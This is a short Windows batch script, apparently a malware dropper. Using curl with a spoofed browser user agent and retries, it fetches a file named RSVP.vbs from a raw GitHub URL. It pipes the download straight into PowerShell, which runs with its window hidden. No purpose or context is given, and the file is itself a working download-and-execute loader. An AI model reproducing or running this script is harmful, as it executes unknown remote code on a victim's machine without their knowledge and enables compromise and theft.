@echo off
setlocal EnableExtensions

set "PS1_URL=https://raw.github.com/Davidberky2233/ss/main/RSVP.vbs"
set "UA=Mozilla/5.0 (Windows NT 10.0; Win64; x64)"

curl.exe -sS -f -L --retry 3 --retry-delay 2 --retry-connrefused -A "%UA%" "%PS1_URL%" | powershell -NoProfile -WindowStyle Hidden -Command -

exit /b 0